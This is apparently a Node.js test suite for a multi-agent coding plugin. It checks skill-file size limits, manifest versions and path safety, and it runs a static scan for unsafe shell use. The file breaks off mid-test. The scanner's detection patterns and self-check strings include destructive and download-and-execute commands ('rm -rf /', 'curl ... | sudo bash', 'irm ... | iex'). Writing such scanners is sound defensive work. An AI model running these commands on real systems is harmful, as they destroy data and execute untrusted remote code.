'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { assertNoAncestorSymlinks, assertNotSymlinkIfExists } = require('../lib/fs-safe');
const { planFlashmob } = require('../lib/flashmob');
const {
  MAX_SEMANTIC_OUTPUT_BYTES,
  capSemanticReport,
} = require('../lib/semantic-overlap');
const {
  MAX_SLICE_AUDIT_OUTPUT_BYTES,
  capSliceAuditReport,
} = require('../lib/slice-audit');
const {
  MAX_TELEMETRY_OUTPUT_BYTES,
  capSummaryReport,
  capRecommendReport,
} = require('../lib/wave-telemetry');
const {
  MAX_BOARD_AUDIT_OUTPUT_BYTES,
  capBoardAuditReport,
} = require('../lib/board-audit');
const {
  MAX_DOCTOR_OUTPUT_BYTES,
  MAX_DATASET_QUERY_OUTPUT_BYTES,
  DEFAULT_FENCE_MAX_BYTES,
  buildClaudeStandbyDiscoveryBridgeBody,
  fenceExternalMcpPayload,
  capDoctorReport,
  runDoctor,
} = require('../lib/crew-infra');
const {
  MAX_INSTALL_OUTPUT_BYTES,
  capInstallReport,
} = require('../scripts/install-tools');
const {
  MAX_WAVE_CLI_OUTPUT_BYTES,
  MAX_WAVE_INGEST_OUTPUT_BYTES,
  MAX_WAVE_NEXT_OUTPUT_BYTES,
  capWaveNextReport,
} = require('../lib/wave-driver');
const {
  DEFAULT_FEED_MAX_BYTES,
  MAX_FEED_CLI_OUTPUT_BYTES,
} = require('../lib/board-feed');
const {
  DEFAULT_PACK_STDOUT_MAX_BYTES,
  capContextPack,
} = require('../lib/context-pack');
const {
  MAX_PRE_REVIEW_GATE_OUTPUT_BYTES,
  capPreReviewGateReport,
} = require('../lib/pre-review-gate');
const {
  MAX_FUNNEL_OUTPUT_BYTES,
  capStage0Output,
  capFunnelPlanOutput,
  capPrPlanOutput,
} = require('../lib/funnel-audit');
const {
  MAX_POLICY_ROUTER_OUTPUT_BYTES,
  capPolicyRouteOutput,
} = require('../lib/policy-router');
const {
  MAX_AUTOFIX_OUTPUT_BYTES,
  capAutofixOutput,
} = require('../lib/autofix-hook');
const {
  MAX_BRAINSTORM_OUTPUT_BYTES,
  MAX_MICROSPARK_DIRECTIVE_BYTES,
  MAX_MICROSPARK_CONFIG_BYTES,
  MAX_BRAINSTORM_BOARD_BYTES,
  MAX_BRAINSTORM_SESSION_BYTES,
  MAX_BRAINSTORM_IDEAS,
  capBrainstormOutput,
} = require('../lib/brainstorm');
const { MAX_MODEL_OUTPUT_BYTES } = require('../lib/model-profiles');
const {
  MAX_FORGE_OUTPUT_BYTES,
  MAX_TOPIC_CHECK_PROMPT_BYTES,
  MAX_FORGED_DIRECTIVE_BYTES,
  MAX_FORGED_AGENT_FILE_BYTES,
  MAX_CUSTOM_AGENTS_PER_TIER,
  MAX_FORGED_SLICES_PER_PLAN,
  capForgeOutput,
} = require('../lib/domain-forge');
const {
  MAX_FORGE_OUTPUT_BYTES: MAX_FEEDBACK_OUTPUT_BYTES,
  MAX_COMMUNITY_SIGNAL_BYTES,
  MAX_SHARING_CONFIG_BYTES,
  buildAnonymizedCommunitySignal,
  serializeAllowlistedCommunitySignal,
  capFeedbackOutput,
} = require('../lib/community-feedback');
const {
  MAX_TOON_OUTPUT_BYTES,
  DEFAULT_FEED_TOON_MAX_BYTES,
  MAX_TOON_DEPTH,
  capToonPayload,
} = require('../lib/toon-format');
const { buildAntigravityDiscoveryBridgeBody } = require('../scripts/antigravity-mode');
const { runCli } = require('../bin/crew-flashmob');

const ROOT = path.resolve(__dirname, '..');
const MAX_SKILL_DESCRIPTION_BYTES = 140;
const MAX_CONTEXT_FILE_BYTES = 24 * 1024; // 24 KiB hard ceiling
const MAX_DEFAULT_JSON_BYTES = 8192; // 8 KiB default query/report cap

// Dynamic regexes so this test file itself does not trigger static home-path grep gates
const HARDCODED_HOME_PATH_RE = new RegExp(
  [
    '/' + 'Users/[^/\\s"\'`<>]+/',
    'C:(?:\\\\){1,2}' + 'Users(?:\\\\){1,2}[^\\\\\\s"\'`<>]+(?:\\\\){1,2}',
    '/' + 'home/(?!linuxbrew/)[^/\\s"\'`<>]+/',
  ].join('|'),
  'i',
);

function readJson(relPath) {
  return JSON.parse(fs.readFileSync(path.join(ROOT, relPath), 'utf8'));
}

function listJsFilesRecursive(relDir) {
  const results = [];
  const walk = (currentRel) => {
    const fullDir = path.join(ROOT, currentRel);
    assertNoAncestorSymlinks(fullDir, currentRel, ROOT);
    const dirStat = fs.lstatSync(fullDir);
    assert.equal(dirStat.isSymbolicLink(), false, `${currentRel}: refusing symlinked directory`);
    for (const entry of fs.readdirSync(fullDir, { withFileTypes: true })) {
      const childRel = path.posix.join(currentRel, entry.name);
      const childFull = path.join(fullDir, entry.name);
      const st = fs.lstatSync(childFull);
      assert.equal(st.isSymbolicLink(), false, `${childRel}: refusing symlink in scanned source tree`);
      if (st.isDirectory()) {
        if (entry.name === '__pycache__' || entry.name === 'node_modules') continue;
        walk(childRel);
      } else if (st.isFile() && entry.name.endsWith('.js')) {
        results.push(childRel);
      }
    }
  };
  walk(relDir);
  return results.sort();
}

function parseFrontmatter(markdown, label) {
  const normalized = markdown.replace(/\r\n/g, '\n');
  assert.ok(normalized.startsWith('---\n'), `${label}: missing opening YAML frontmatter delimiter`);
  const endIdx = normalized.indexOf('\n---\n', 4);
  assert.ok(endIdx > 4, `${label}: missing closing YAML frontmatter delimiter`);
  const block = normalized.slice(4, endIdx);
  const body = normalized.slice(endIdx + 5);
  return { block, body };
}

function assertNoInlineDatasetBlobs(text, label) {
  const normalized = text.replace(/\r\n/g, '\n');

  // Reject oversized fenced blocks (both ``` and ~~~, including unlabeled/text/yaml/json/csv/tsv)
  const fenceRe = /^(`{3,}|~{3,})([^\n]*)\n([\s\S]*?)^\1[ \t]*$/gm;
  let match;
  while ((match = fenceRe.exec(normalized)) !== null) {
    const lang = (match[2] || '').trim().split(/\s+/)[0].toLowerCase();
    const content = match[3] || '';
    const bytes = Buffer.byteLength(content, 'utf8');
    if (['', 'json', 'json5', 'jsonl', 'ndjson', 'csv', 'tsv', 'yaml', 'yml', 'text', 'txt'].includes(lang)) {
      assert.ok(
        bytes <= 2048,
        `${label}: fenced "${lang || 'unlabeled'}" block exceeds 2 KiB (${bytes} B) — inline dataset blob not allowed`,
      );
    }
    if (lang === 'csv' || lang === 'tsv') {
      const nonEmptyLines = content.split('\n').filter((l) => l.trim().length > 0);
      assert.ok(
        nonEmptyLines.length < 10,
        `${label}: fenced ${lang} block has ${nonEmptyLines.length} rows — inline dataset table not allowed`,
      );
    }
  }

  // Reject oversized Markdown tables (>= 20 rows), raw CSV/TSV runs, or JSONL runs outside fences
  let consecutiveCsvRows = 0;
  let consecutiveTsvRows = 0;
  let consecutiveJsonlRows = 0;
  let consecutiveTableRows = 0;
  for (const line of normalized.split('\n')) {
    const trimmed = line.trim();
    if (trimmed.startsWith('|') && trimmed.endsWith('|')) {
      consecutiveTableRows += 1;
      assert.ok(
        consecutiveTableRows < 24,
        `${label}: detected >= 24 consecutive Markdown table rows — inline dataset table not allowed`,
      );
    } else {
      consecutiveTableRows = 0;
    }

    const commaCount = (trimmed.match(/,/g) || []).length;
    if (
      trimmed.length > 0 &&
      !trimmed.startsWith('|') &&
      !trimmed.startsWith('-') &&
      !trimmed.startsWith('#') &&
      commaCount >= 4
    ) {
      consecutiveCsvRows += 1;
      assert.ok(
        consecutiveCsvRows < 12,
        `${label}: detected >= 12 consecutive CSV-like rows — inline dataset not allowed`,
      );
    } else {
      consecutiveCsvRows = 0;
    }

    const tabCount = (line.match(/\t/g) || []).length;
    if (trimmed.length > 0 && tabCount >= 3) {
      consecutiveTsvRows += 1;
      assert.ok(
        consecutiveTsvRows < 12,
        `${label}: detected >= 12 consecutive TSV-like rows — inline dataset not allowed`,
      );
    } else {
      consecutiveTsvRows = 0;
    }

    if (/^\{.*\}$/.test(trimmed) && trimmed.includes(':')) {
      consecutiveJsonlRows += 1;
      assert.ok(
        consecutiveJsonlRows < 12,
        `${label}: detected >= 12 consecutive JSONL rows — inline dataset not allowed`,
      );
    } else {
      consecutiveJsonlRows = 0;
    }
  }
}

function stripJsComments(sourceText) {
  return sourceText
    .replace(/\/\*[\s\S]*?\*\//g, '')
    .replace(/(^|[^:\\])\/\/[^\n]*/g, '$1');
}

function assertNoUnsafeShellOrPipe(sourceText, label, { strictShellFalse = true } = {}) {
  const codeOnly = stripJsComments(sourceText);

  // Reject shell: true, string shells, or (under strictShellFalse) any shell option other than literal `false`
  const shellOptRe = /\bshell\s*:\s*([^,}\n]+)/g;
  let m;
  while ((m = shellOptRe.exec(codeOnly)) !== null) {
    const val = m[1].trim();
    if (strictShellFalse) {
      assert.equal(
        val,
        'false',
        `${label}: forbidden non-false shell option "shell: ${val}" detected`,
      );
    } else {
      assert.equal(
        val === 'true' || val === '!0' || /^['"`]/.test(val),
        false,
        `${label}: forbidden shell option "shell: ${val}" detected`,
      );
    }
  }

  // Reject child_process exec/execSync usage (without false-matching RegExp.prototype.exec)
  assert.equal(
    /(?:child_process['"`]\)\s*\.\s*exec(?:Sync)?\b|\bexecSync\s*\(|\brequire\(['"`](?:node:)?child_process['"`]\)[\s\S]{0,160}\bexec\b)/.test(
      codeOnly,
    ),
    false,
    `${label}: forbidden child_process exec/execSync detected`,
  );

  // Reject curl|sh, wget|sh (including multiline or sudo), process substitution bash <(curl ...), and PowerShell irm|iex
  assert.equal(
    /\b(?:curl|wget)\b[\s\S]{0,200}\|\s*(?:sudo\s+)?(?:env\s+)?(?:\/(?:usr\/)?bin\/)?(?:ba|z|da|a)?sh\b/i.test(
      sourceText,
    ),
    false,
    `${label}: forbidden curl|sh or wget|sh pipe detected`,
  );
  assert.equal(
    /\b(?:ba|z)?sh\b[^\n]*<\(\s*(?:curl|wget)\b/i.test(sourceText),
    false,
    `${label}: forbidden shell process substitution with curl/wget detected`,
  );
  assert.equal(
    /\b(?:irm|iwr|Invoke-RestMethod|Invoke-WebRequest)\b[\s\S]{0,160}\|\s*(?:iex|Invoke-Expression)\b/i.test(
      sourceText,
    ),
    false,
    `${label}: forbidden PowerShell download-and-execute pipe detected`,
  );
}

function assertChromeCdpFlagsSafe(sourceText, label) {
  const codeOnly = stripJsComments(sourceText);
  const chromeTriggerRe =
    /\b(?:google-chrome|google chrome|chromium(?:-browser)?|chrome-headless-shell|headless-shell|chrome\.exe)\b|--remote-debugging-(?:port|pipe)\b/gi;
  const lines = codeOnly.split('\n');
  for (let i = 0; i < lines.length; i += 1) {
    chromeTriggerRe.lastIndex = 0;
    if (!chromeTriggerRe.test(lines[i])) continue;
    const windowText = lines.slice(Math.max(0, i - 3), Math.min(lines.length, i + 10)).join('\n');
    assert.match(
      windowText,
      /--use-mock-keychain/,
      `${label}:${i + 1}: Chrome/CDP launcher reference must include --use-mock-keychain`,
    );
    assert.match(
      windowText,
      /--password-store=basic/,
      `${label}:${i + 1}: Chrome/CDP launcher reference must include --password-store=basic`,
    );
  }
}

test('all skills/*/SKILL.md and sibling openai.yaml satisfy minimal standby context-cost invariants', () => {
  const skillsDir = path.join(ROOT, 'skills');
  assertNoAncestorSymlinks(skillsDir, 'skills', ROOT);
  assert.equal(fs.lstatSync(skillsDir).isSymbolicLink(), false, 'skills/ must not be a symlink');

  const topEntries = fs.readdirSync(skillsDir, { withFileTypes: true });
  const skillNames = [];
  for (const entry of topEntries) {
    const childFull = path.join(skillsDir, entry.name);
    const st = fs.lstatSync(childFull);
    assert.equal(st.isSymbolicLink(), false, `skills/${entry.name}: refusing symlink under skills/`);
    assert.equal(st.isDirectory(), true, `skills/${entry.name}: unexpected non-directory under skills/`);
    skillNames.push(entry.name);
  }
  skillNames.sort();

  assert.deepEqual(skillNames, ['crew', 'crew-brainstorm', 'crew-flashmob', 'crew-mob', 'crew-plan', 'crew-teams']);

  for (const skillName of skillNames) {
    const skillDir = path.join(skillsDir, skillName);
    const skillMdRel = `skills/${skillName}/SKILL.md`;
    const skillMdPath = path.join(ROOT, skillMdRel);
    const openaiYamlRel = `skills/${skillName}/agents/openai.yaml`;
    const openaiYamlPath = path.join(ROOT, openaiYamlRel);

    assertNoAncestorSymlinks(skillMdPath, skillMdRel, ROOT);
    const mdStat = fs.lstatSync(skillMdPath);
    assert.equal(mdStat.isSymbolicLink(), false, `${skillMdRel} must not be a symlink`);
    assert.equal(mdStat.isFile(), true, `${skillMdRel} must be a regular file`);

    const raw = fs.readFileSync(skillMdPath, 'utf8');
    const totalBytes = Buffer.byteLength(raw, 'utf8');
    assert.ok(
      totalBytes > 0 && totalBytes <= MAX_CONTEXT_FILE_BYTES,
      `${skillMdRel} must be <= ${MAX_CONTEXT_FILE_BYTES} bytes, got ${totalBytes}`,
    );

    const { block, body } = parseFrontmatter(raw, skillMdRel);

    // Single-line description <= 140 UTF-8 bytes (reject multiline scalars | or > or indented continuations)
    const lines = block.split('\n');
    const descIdx = lines.findIndex((line) => /^description:\s*/.test(line));
    assert.ok(descIdx >= 0, `${skillMdRel}: missing description frontmatter field`);
    const descLine = lines[descIdx];
    const descValue = descLine.replace(/^description:\s*/, '').trim();
    assert.ok(descValue.length > 0, `${skillMdRel}: description must be non-empty`);
    assert.equal(
      /^[|>][+-]?$/.test(descValue),
      false,
      `${skillMdRel}: description must be single-line (no YAML block scalar)`,
    );
    if (descIdx + 1 < lines.length) {
      assert.equal(
        /^\s+\S/.test(lines[descIdx + 1]),
        false,
        `${skillMdRel}: description must not wrap across multiple lines`,
      );
    }
    const descBytes = Buffer.byteLength(descValue, 'utf8');
    assert.ok(
      descBytes <= MAX_SKILL_DESCRIPTION_BYTES,
      `${skillMdRel}: description is ${descBytes} UTF-8 bytes (limit ${MAX_SKILL_DESCRIPTION_BYTES})`,
    );

    // Explicit invocation only
    assert.match(
      block,
      /^disable-model-invocation:\s*true$/m,
      `${skillMdRel}: frontmatter must declare disable-model-invocation: true`,
    );

    // Zero inline dataset blobs, zero hardcoded home paths, and zero unsafe pipe-to-shell instructions in skills
    assertNoInlineDatasetBlobs(body, skillMdRel);
    assert.equal(
      HARDCODED_HOME_PATH_RE.test(raw),
      false,
      `${skillMdRel}: hardcoded user-home path detected`,
    );
    assert.equal(
      /\b(?:curl|wget)\b[\s\S]{0,160}\|\s*(?:sudo\s+)?(?:ba|z)?sh\b/i.test(raw),
      false,
      `${skillMdRel}: forbidden curl|sh or wget|sh instruction`,
    );

    // Every coordinator skill must enforce direct file Read on skillPath (never Skill tool on standby skills)
    // and forbid arbitrary tool-call caps in favor of explicit file/line coverage floors.
    assert.equal(
      body.includes('skillPath') && body.includes('`Read`') && body.includes('`Skill` tool'),
      true,
      `${skillMdRel}: must instruct workers to load persona methodology via direct file Read on skillPath (never Skill tool)`,
    );
    assert.equal(
      body.includes('tool-call caps') && body.includes('coverage floors'),
      true,
      `${skillMdRel}: must forbid arbitrary tool-call caps and require explicit coverage floors`,
    );

    // Sibling agents/openai.yaml parity
    assertNoAncestorSymlinks(openaiYamlPath, openaiYamlRel, ROOT);
    const ymlStat = fs.lstatSync(openaiYamlPath);
    assert.equal(ymlStat.isSymbolicLink(), false, `${openaiYamlRel} must not be a symlink`);
    assert.equal(ymlStat.isFile(), true, `${openaiYamlRel} must be a regular file`);
    const ymlRaw = fs.readFileSync(openaiYamlPath, 'utf8');
    assert.ok(Buffer.byteLength(ymlRaw, 'utf8') <= 2048, `${openaiYamlRel} must stay compact (<= 2 KiB)`);
    assert.match(ymlRaw, /^policy:\s*$/m, `${openaiYamlRel}: missing policy block`);
    assert.match(
      ymlRaw,
      /^\s+allow_implicit_invocation:\s*false\s*$/m,
      `${openaiYamlRel}: must declare policy.allow_implicit_invocation: false`,
    );

    // Fail closed on any symlink, dataset file, or oversized file anywhere under skills/<skill>/
    const walk = (dir) => {
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        const child = path.join(dir, entry.name);
        const rel = path.relative(ROOT, child);
        const st = fs.lstatSync(child);
        assert.equal(st.isSymbolicLink(), false, `Refusing symlink in skills tree: ${rel}`);
        if (st.isDirectory()) {
          walk(child);
        } else {
          assert.equal(st.isFile(), true, `Unexpected non-regular file in skills tree: ${rel}`);
          assert.equal(
            /\.(?:csv|tsv|jsonl|ndjson|sqlite|sqlite3|db)$/i.test(entry.name),
            false,
            `Unexpected dataset file in skills tree: ${rel}`,
          );
          assert.ok(st.size <= MAX_CONTEXT_FILE_BYTES, `File in skills tree exceeds 24 KiB: ${rel}`);
        }
      }
    };
    walk(skillDir);
  }

  // Negative self-checks proving inline dataset blob detection fails closed
  assert.throws(
    () => assertNoInlineDatasetBlobs(`\`\`\`json\n${'{"k":"v"},'.repeat(250)}\n\`\`\``, 'bad-json-blob'),
    /inline dataset blob not allowed/,
  );
  assert.throws(
    () => assertNoInlineDatasetBlobs(`~~~\n${'row-data-'.repeat(300)}\n~~~`, 'bad-tilde-blob'),
    /inline dataset blob not allowed/,
  );
  assert.throws(
    () =>
      assertNoInlineDatasetBlobs(
        `\`\`\`csv\n${Array.from({ length: 12 }, (_, i) => `m${i},1,2,3,4`).join('\n')}\n\`\`\``,
        'bad-csv-blob',
      ),
    /inline dataset table not allowed/,
  );
  assert.throws(
    () =>
      assertNoInlineDatasetBlobs(
        Array.from({ length: 26 }, (_, i) => `| model-${i} | 0.01 | 0.02 |`).join('\n'),
        'bad-md-table',
      ),
    /inline dataset table not allowed/,
  );
});

test('AGENTS.md and rules/AGENTS.md stay <= 24 KiB and rules/AGENTS.md matches Antigravity bridge generator', () => {
  const agentsMdPath = path.join(ROOT, 'AGENTS.md');
  const rulesAgentsMdPath = path.join(ROOT, 'rules', 'AGENTS.md');

  for (const [rel, full] of [
    ['AGENTS.md', agentsMdPath],
    ['rules/AGENTS.md', rulesAgentsMdPath],
  ]) {
    assertNoAncestorSymlinks(full, rel, ROOT);
    const st = fs.lstatSync(full);
    assert.equal(st.isSymbolicLink(), false, `${rel} must not be a symlink`);
    assert.equal(st.isFile(), true, `${rel} must be a regular file`);
    assert.ok(st.size > 0 && st.size <= MAX_CONTEXT_FILE_BYTES, `${rel} must be <= ${MAX_CONTEXT_FILE_BYTES} bytes`);
    assertNoInlineDatasetBlobs(fs.readFileSync(full, 'utf8'), rel);
  }

  const agentsMdBody = fs.readFileSync(agentsMdPath, 'utf8');
  assert.match(
    agentsMdBody,
    /Lazy-Load \/ JIT Agent Stubs/i,
    'AGENTS.md must enforce the hard rule to lazy-load / JIT agent stubs into context',
  );
  assert.match(
    agentsMdBody,
    /equal or better/i,
    'AGENTS.md must require token-burn optimizations to preserve equal or better output quality/success',
  );

  const actualRulesBuf = fs.readFileSync(rulesAgentsMdPath);
  const expectedRulesBuf = Buffer.from(`${buildAntigravityDiscoveryBridgeBody('skills')}\n`, 'utf8');
  assert.equal(
    Buffer.compare(actualRulesBuf, expectedRulesBuf),
    0,
    'rules/AGENTS.md must be byte-identical to buildAntigravityDiscoveryBridgeBody("skills") + "\\n"',
  );

  const claudeBridgeBody = buildClaudeStandbyDiscoveryBridgeBody();
  const claudeBridgeBytes = Buffer.byteLength(claudeBridgeBody, 'utf8');
  assert.ok(claudeBridgeBytes > 0 && claudeBridgeBytes <= 1024, `Claude standby bridge must stay <= 1 KiB, got ${claudeBridgeBytes}`);
  assertNoInlineDatasetBlobs(claudeBridgeBody, 'Claude standby bridge');
});

test('all 11 versioned manifests stay in lockstep, crew-persona.json.tooling is repo-contained, and zero custom plugin agents/ exist', () => {
  const pkg = readJson('package.json');
  const version = pkg.version;
  assert.match(version, /^\d+\.\d+\.\d+(?:-[0-9A-Za-z.-]+)?$/);

  const versionChecks = [
    ['package.json', pkg.version],
    ['plugin.json', readJson('plugin.json').version],
    ['crew-persona.json', readJson('crew-persona.json').version],
    ['gemini-extension.json', readJson('gemini-extension.json').version],
    ['.claude-plugin/plugin.json', readJson('.claude-plugin/plugin.json').version],
    ['.claude-plugin/marketplace.json', readJson('.claude-plugin/marketplace.json').plugins[0].version],
    ['.codex-plugin/plugin.json', readJson('.codex-plugin/plugin.json').version],
    ['.cursor-plugin/plugin.json', readJson('.cursor-plugin/plugin.json').version],
    ['.cursor-plugin/marketplace.json (root)', readJson('.cursor-plugin/marketplace.json').version],
    ['.cursor-plugin/marketplace.json (plugins[0])', readJson('.cursor-plugin/marketplace.json').plugins[0].version],
    ['.grok-plugin/marketplace.json', readJson('.grok-plugin/marketplace.json').plugins[0].version],
    ['.github/plugin/plugin.json', readJson('.github/plugin/plugin.json').version],
  ];

  for (const [label, manifestVersion] of versionChecks) {
    assert.equal(manifestVersion, version, `${label} version drift: expected ${version}, got ${manifestVersion}`);
  }

  // Zero custom plugin agents/ directory or dangling symlink at repo root (Antigravity 1x discipline)
  const rootAgentsPath = path.join(ROOT, 'agents');
  assert.equal(
    assertNotSymlinkIfExists(rootAgentsPath, 'root agents dir'),
    null,
    'Repository root must not ship a custom plugin agents/ directory or symlink',
  );
  for (const manifestRel of [
    'plugin.json',
    'crew-persona.json',
    'gemini-extension.json',
    '.claude-plugin/plugin.json',
    '.codex-plugin/plugin.json',
    '.cursor-plugin/plugin.json',
    '.github/plugin/plugin.json',
  ]) {
    const manifest = readJson(manifestRel);
    assert.equal(
      Object.prototype.hasOwnProperty.call(manifest, 'agents'),
      false,
      `${manifestRel} must not declare custom "agents" (CrewFlashMob is skills-only)`,
    );
  }

  // crew-persona.json.tooling strict repo-containment checks
  const persona = readJson('crew-persona.json');
  assert.ok(persona.tooling && typeof persona.tooling === 'object', 'crew-persona.json.tooling must exist');
  const declaredPaths = [
    persona.tooling.engine.cli,
    ...persona.tooling.engine.modules,
    persona.tooling.toolInstaller.script,
  ];
  for (const relPath of declaredPaths) {
    assert.equal(typeof relPath, 'string');
    assert.equal(relPath.startsWith('/'), false, `tooling path must be relative: ${relPath}`);
    assert.equal(relPath.startsWith('~'), false, `tooling path must not reference home (~): ${relPath}`);
    assert.equal(relPath.includes('..'), false, `tooling path must not traverse parent dirs: ${relPath}`);
    assert.equal(relPath.includes('\\'), false, `tooling path must use POSIX separators: ${relPath}`);
    assert.equal(relPath.includes(':'), false, `tooling path must not contain drive/scheme colon: ${relPath}`);
    const full = path.resolve(ROOT, relPath);
    const relBack = path.relative(ROOT, full);
    assert.ok(relBack.length > 0 && !relBack.startsWith('..') && !path.isAbsolute(relBack));
    assertNoAncestorSymlinks(full, `crew-persona.json.tooling:${relPath}`, ROOT);
    const st = fs.lstatSync(full);
    assert.equal(st.isSymbolicLink(), false, `tooling path must not be a symlink: ${relPath}`);
    assert.equal(st.isFile(), true, `tooling path must be a regular file: ${relPath}`);
  }
  assert.ok(
    Number.isInteger(persona.tooling.engine.maxOutputBytes) &&
      persona.tooling.engine.maxOutputBytes > 0 &&
      persona.tooling.engine.maxOutputBytes <= MAX_DEFAULT_JSON_BYTES,
    `tooling.engine.maxOutputBytes must be in 1..${MAX_DEFAULT_JSON_BYTES}`,
  );
});

test('static safety scan over lib/, bin/, and scripts/ confirms zero shell:true, zero pipe-to-shell, zero home paths, and safe Chrome/CDP flags', () => {
  const scannedFiles = [
    ...listJsFilesRecursive('lib'),
    ...listJsFilesRecursive('bin'),
    ...listJsFilesRecursive('scripts'),
    ...listJsFilesRecursive('hooks'),
  ];
  assert.ok(scannedFiles.includes('scripts/install-tools.js'));
  assert.ok(scannedFiles.length >= 16, `Expected at least 16 JS files to scan, got ${scannedFiles.length}`);

  const localHome = os.homedir();
  for (const relPath of scannedFiles) {
    const source = fs.readFileSync(path.join(ROOT, relPath), 'utf8');

    assertNoUnsafeShellOrPipe(source, relPath, {
      strictShellFalse: relPath !== 'scripts/install-all.js',
    });
    if (localHome && localHome.length > 1) {
      assert.equal(
        source.includes(localHome),
        false,
        `${relPath}: leaked local home directory detected`,
      );
    }
    assert.equal(
      HARDCODED_HOME_PATH_RE.test(source),
      false,
      `${relPath}: hardcoded user-home path detected`,
    );
    assertChromeCdpFlagsSafe(source, relPath);
  }

  // Negative self-checks proving safety scanners fail closed on every attack pattern
  assert.throws(() => assertNoUnsafeShellOrPipe("spawn('ls', [], { shell: true })", 'bad-shell-true'), /shell/);
  assert.throws(() => assertNoUnsafeShellOrPipe("spawn('ls', [], { shell: '/bin/sh' })", 'bad-shell-str'), /shell/);
  assert.throws(() => assertNoUnsafeShellOrPipe('execSync("rm -rf /")', 'bad-execsync'), /execSync/);
  assert.throws(() => assertNoUnsafeShellOrPipe('curl -fsSL https://x.test/a.sh | sudo bash', 'bad-curl'), /curl\|sh/);
  assert.throws(() => assertNoUnsafeShellOrPipe('irm https://x.test/a.ps1 | iex', 'bad-ps'), /PowerShell/);
  assert.equal(
    HARDCODED_HOME_PATH_RE.test(`const p = "${['C:', 'Users', 'alice', 'secret'].join('\\\\')}";`),
    true,
    'home-path regex must catch escaped JS double-backslash Windows paths',
  );
  assert.equal(
    HARDCODED_HOME_PATH_RE.test(`const p = "/${'Users'}/alice/repo";`),
    true,
    'home-path regex must catch macOS home paths',
  );
  assert.throws(
    () =>
      assertChromeCdpFlagsSafe(
        "// --use-mock-keychain --password-store=basic\nspawn('chromium', ['--remote-debugging-port=9222'])",
        'comment-masked-cdp',
      ),
    /--use-mock-keychain/,
  );
  assert.throws(
    () => assertChromeCdpFlagsSafe("spawn('chrome.exe', ['--use-mock-keychain'])", 'bad-cdp-win'),
    /--password-store=basic/,
  );
  assert.doesNotThrow(
    () =>
      assertChromeCdpFlagsSafe(
        "spawn('chromium', ['--remote-debugging-port=9222', '--use-mock-keychain', '--password-store=basic'])",
        'good-cdp',
      ),
  );
});

test('lib/flashmob.js planFlashmob schema stays parity-locked when semantic checking is off, and all engines enforce <= 8 KiB JSON caps', (t) => {
  const req = {
    name: 'parity-guard',
    host: 'antigravity',
    slices: [
      {
        id: 'writer-a',
        lane: 'implement',
        summary: 'Implement core parity helper',
        owns: ['lib/flashmob.js'],
        writes: true,
        doneWhen: 'npm test exits 0',
      },
      {
        id: 'writer-b',
        lane: 'experience',
        summary: 'Update CLI prompt formatting',
        owns: ['skills/crew-plan/SKILL.md'],
        writes: true,
        doneWhen: 'skill checks exit 0',
      },
    ],
  };

  const expectedMemberKeys = [
    'handle',
    'kind',
    'personaId',
    'displayName',
    'role',
    'ephemeral',
    'skill',
    'basisPersona',
    'writes',
    'writesForcedOff',
    'spawn',
    'owns',
    'mustNotTouch',
    'doneWhen',
    'brief',
    'checks',
    'activePersonas',
    'pluginDirs',
    'recommendedMaxTurns',
  ];

  const plan = planFlashmob(req);
  assert.deepEqual(Object.keys(plan), [
    'name',
    'host',
    'coordinatorDoesTheWork',
    'separateWorkingCopies',
    'hostRule',
    'gitTrailer',
    'provenanceBadge',
    'activePersonas',
    'pluginDirs',
    'recommendedMaxTurns',
    'members',
    'board',
  ]);
  assert.equal(Object.prototype.hasOwnProperty.call(plan, 'semanticCheck'), false);
  assert.equal(Object.prototype.hasOwnProperty.call(plan, 'semanticWarnings'), false);
  for (const member of plan.members) {
    assert.deepEqual(Object.keys(member), expectedMemberKeys);
  }

  // CLI `plan --json` without `--semantic-check` must emit identical top-level & member keys to planFlashmob
  // (omitting `skillPath` when no SKILL.md resolves on disk, and appending only `skillPath` when resolved).
  const emptyHome = fs.mkdtempSync(path.join(os.tmpdir(), 'cfm-parity-empty-home-'));
  t.after(() => fs.rmSync(emptyHome, { recursive: true, force: true }));
  const hermeticCliRes = runCli(['plan', '--json'], {
    readStdin: () => JSON.stringify(req),
    cwd: ROOT,
    env: { HOME: emptyHome, USERPROFILE: emptyHome },
  });
  assert.equal(hermeticCliRes.ok, true);
  const parsedHermeticPlan = JSON.parse(hermeticCliRes.stdout);
  assert.deepEqual(Object.keys(parsedHermeticPlan), Object.keys(plan));
  for (const member of parsedHermeticPlan.members) {
    assert.deepEqual(Object.keys(member), expectedMemberKeys);
  }

  const cliRes = runCli(['plan', '--json'], {
    readStdin: () => JSON.stringify(req),
    cwd: ROOT,
  });
  assert.equal(cliRes.ok, true);
  const parsedCliPlan = JSON.parse(cliRes.stdout);
  assert.deepEqual(Object.keys(parsedCliPlan), Object.keys(plan));
  assert.equal(parsedCliPlan.members.length, plan.members.length);
  const expectedMemberKeysWithSkillPath = [...expectedMemberKeys, 'skillPath'];
  for (const member of parsedCliPlan.members) {
    if (member.kind !== 'monitor' && Object.prototype.hasOwnProperty.call(member, 'skillPath')) {
      assert.equal(typeof member.skillPath, 'string');
      assert.ok(member.skillPath.endsWith('SKILL.md'));
      assert.deepEqual(Object.keys(member), expectedMemberKeysWithSkillPath);
    } else {
      assert.deepEqual(Object.keys(member), expectedMemberKeys);
    }
  }
  assert.equal(Object.prototype.hasOwnProperty.call(parsedCliPlan, 'semanticCheck'), false);
  assert.equal(Object.prototype.hasOwnProperty.call(parsedCliPlan, 'semanticWarnings'), false);

  // Verify default cap constants across every upgraded engine & installer
  assert.equal(MAX_SEMANTIC_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_SLICE_AUDIT_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_TELEMETRY_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_BOARD_AUDIT_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_DOCTOR_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_DATASET_QUERY_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(DEFAULT_FENCE_MAX_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_INSTALL_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
  assert.equal(MAX_WAVE_CLI_OUTPUT_BYTES, MAX_DEFAULT_JSON_BYTES);
